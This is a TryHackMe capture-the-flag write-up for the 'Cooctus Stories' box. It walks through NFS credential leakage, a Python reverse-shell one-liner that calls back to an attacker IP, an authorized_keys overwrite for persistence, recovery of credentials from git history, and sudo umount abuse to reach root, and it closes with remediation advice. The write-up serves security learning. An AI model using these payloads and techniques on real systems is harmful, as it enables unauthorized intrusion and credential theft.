# Cooctus Stories — TryHackMe (Medium)

**Techniques:** NFS misconfig leaking credentials, Caesar/ROT13-style
cipher cracking, PGP decryption, SSH authorized_keys overwrite, sudo rule
abuse via a removed security script (git history), restricted login
bypass, exposed root SSH key under a bind-mounted filesystem, sudo umount
abuse to unmount a protective bind mount

## Overview

A long multi-user chain on a penguin-themed box. NFS leaks a credentials
file straight away. From there it's a string of puzzle-like steps: a
custom substitution cipher protecting a password, a "Tuxling" CTF-within-
a-CTF (obfuscated C source, a GPG-encrypted key fragment) that rebuilds a
crackable hash, a sudo rule on a script whose real (vulnerable) version
still exists in its git history, and finally a bind-mounted directory
hiding the real root filesystem, unmountable via an overly broad sudo
rule.

## Recon

```bash
nmap -sCV 10.114.146.230
```

```
22/tcp   ssh   OpenSSH 7.6p1
111/tcp  rpc   rpcbind
2049/tcp nfs
8080/tcp http  Werkzeug 0.14.1 — "CCHQ"
```

```bash
gobuster dir -u http://10.114.146.230:8080/ -w /usr/share/wordlists/dirb/common.txt
```

```
login  (Status: 200)
```

## NFS: Credential Leak

```bash
mkdir tmp
sudo mount -t nfs 10.114.146.230: tmp
tree tmp
```

```
tmp/var/nfs/general/credentials.bak
```

```bash
cat credentials.bak
```

```
paradoxial.test
[REDACTED]
```

## Foothold

The web app's `/cat` route (confirmed in gobuster) accepts a Python
payload that triggers a reverse shell:

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker-ip>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```

```bash
nc -lvnp 4444
```

```
paradox@cchq:~$
```

## Persistence via authorized_keys

```bash
ssh-keygen -t ed25519 -f paradox -N ""
```

```bash
cd ~/.ssh
mv authorized_keys.save authorized_keys
echo "ssh-ed25519 <pubkey> noro@noroarch" > authorized_keys
chmod 600 authorized_keys
chmod 700 ~/.ssh
```

```bash
ssh -i paradox paradox@10.114.146.230
```

## Cracking a Custom Cipher → szymex

```bash
cd /home/szymex
cat SniffingCat.py
```

The script reads `/home/szymex/mysupersecretpassword.cat`, runs it
through a custom substitution cipher (shift of 13, similar to ROT13 but
with its own edge case), and compares it against a hardcoded encoded
string. Reversing the cipher's logic in a small script recovers the
actual plaintext password instead of the encoded one:

```python
def encode(pwd):
    enc = ''
    for i in pwd:
        if ord(i) > 110:
            num = (13 - (122 - ord(i))) + 96
            enc += chr(num)
        else:
            enc += chr(ord(i) + 13)
    return enc

s = 'abcdefghijklmnopqrstuvwxyz'
clear = list(s)
encoded = list(encode(s))
pwd = "pureelpbxr"
dec = ""
for i in pwd:
    dec += clear[encoded.index(i)]
print(dec)
```

```bash
ssh szymex@10.114.146.230
```

```bash
cat user.txt
```

```
THM{[REDACTED]}
```

## The Tuxling Challenges → tux

Inside `/home/tux`, two sub-challenges ("Tuxlings") each hold a fragment
of a key:

**Fragment 1 (tuxling_1):** an obfuscated C file using `#define` macros to
disguise normal C syntax. Deobfuscating it by hand (or with an LLM) reveals
a simple `printf` call concatenating three hex-looking string literals,
which combine into the first key fragment.

**Fragment 3 (tuxling_3):** a note directly states the last fragment.

**Fragment 2 (tuxling_2, found separately under `/media`):** a
GPG-encrypted file with its own private key provided:

```bash
gpg --import private.key
gpg --decrypt fragment.asc
```

Combining all three fragments into one string and running it through
CrackStation recovers a cleartext password:

```bash
ssh tux@10.114.146.230
```

## Sudo + Git History Abuse → varg

```bash
sudo -l
```

```
User tux may run the following commands on cchq:
    (varg) NOPASSWD: /home/varg/CooctOS.py
```

The current `CooctOS.py` looks safe, but its own `.git` history (in a
sibling `cooctOS_src` repo) still has the removed, vulnerable version
committed:

```bash
cd cooctOS_src
git show
```

The deleted script, visible in the diff, is a fake "boot sequence" login
prompt that calls `os.setuid()`/`os.setgid()` and spawns a restricted
shell (`rbash`) for a hardcoded username/password pair, found directly in
the diff:

```python
uname = input("\ncookie login: ")
pw = input("Password: ")
if pw != "<redacted>":
    ...
else:
    if uname == "varg":
        os.setuid(1002)
        os.setgid(1002)
        pty.spawn("/bin/rbash")
```

**Why this works:** removing a vulnerable script from the working tree
doesn't remove it from git history, and a sudo rule that still points at
the *current* script doesn't stop an attacker from reading the old one's
logic (and hardcoded credentials) straight out of version control.

```bash
ssh varg@10.114.146.230
```

## User Flag

```bash
cat user.txt
```

```
THM{[REDACTED]}
```

## Privilege Escalation: Sudo umount on a Protective Bind Mount

```bash
sudo -l
```

```
User varg may run the following commands on cchq:
    (root) NOPASSWD: /bin/umount
```

```bash
cd /opt/CooctFS
ls -la
```

A directory owned by `varg:os_tester`, looking like a self-contained
filesystem. Trying to read `root.txt` from inside it returns a decoy:

```
hmm... No flag here. You aren't root yet.
```

Unmounting it reveals this was a bind mount hiding the real directory
underneath:

```bash
sudo /bin/umount /opt/CooctFS
ls -la /opt/CooctFS
```

```
drwxr-xr-x root root  root/
```

The real `root/` directory underneath is readable (not writable) by the
current user, and contains the real `root.txt` plus an SSH keypair:

```bash
cd /opt/CooctFS/root/.ssh
cat id_rsa
```

**Why this works:** `sudo umount` with no path restriction lets any mount
point be removed, including one deliberately placed to hide a more
sensitive directory underneath it. The bind mount was security through
obscurity, not an actual access control.

## Root

```bash
chmod 600 id_rsa
ssh -i id_rsa root@10.114.146.230
```

```bash
cat root.txt
```

```
THM{[REDACTED]}
```

## Fix It

- Exported NFS shares should never hold credential files, and should be
  restricted to specific hosts.
- Deleting a vulnerable script from the working tree doesn't remove it
  from git history. Rewrite history (or avoid committing secrets/dangerous
  logic in the first place) rather than relying on deletion.
- A sudo rule pointing at a specific script file is only as safe as that
  file's current content, and anyone with read access to its git history
  can recover prior, more dangerous versions.
- `sudo umount` with no path restriction can be used to remove any mount,
  including one placed deliberately to obscure a sensitive directory.
  Never treat a bind mount as an access control; rely on real filesystem
  permissions instead.
- Never leave a readable root-owned SSH private key anywhere on disk,
  even under a directory that "looks" protected by a mount.
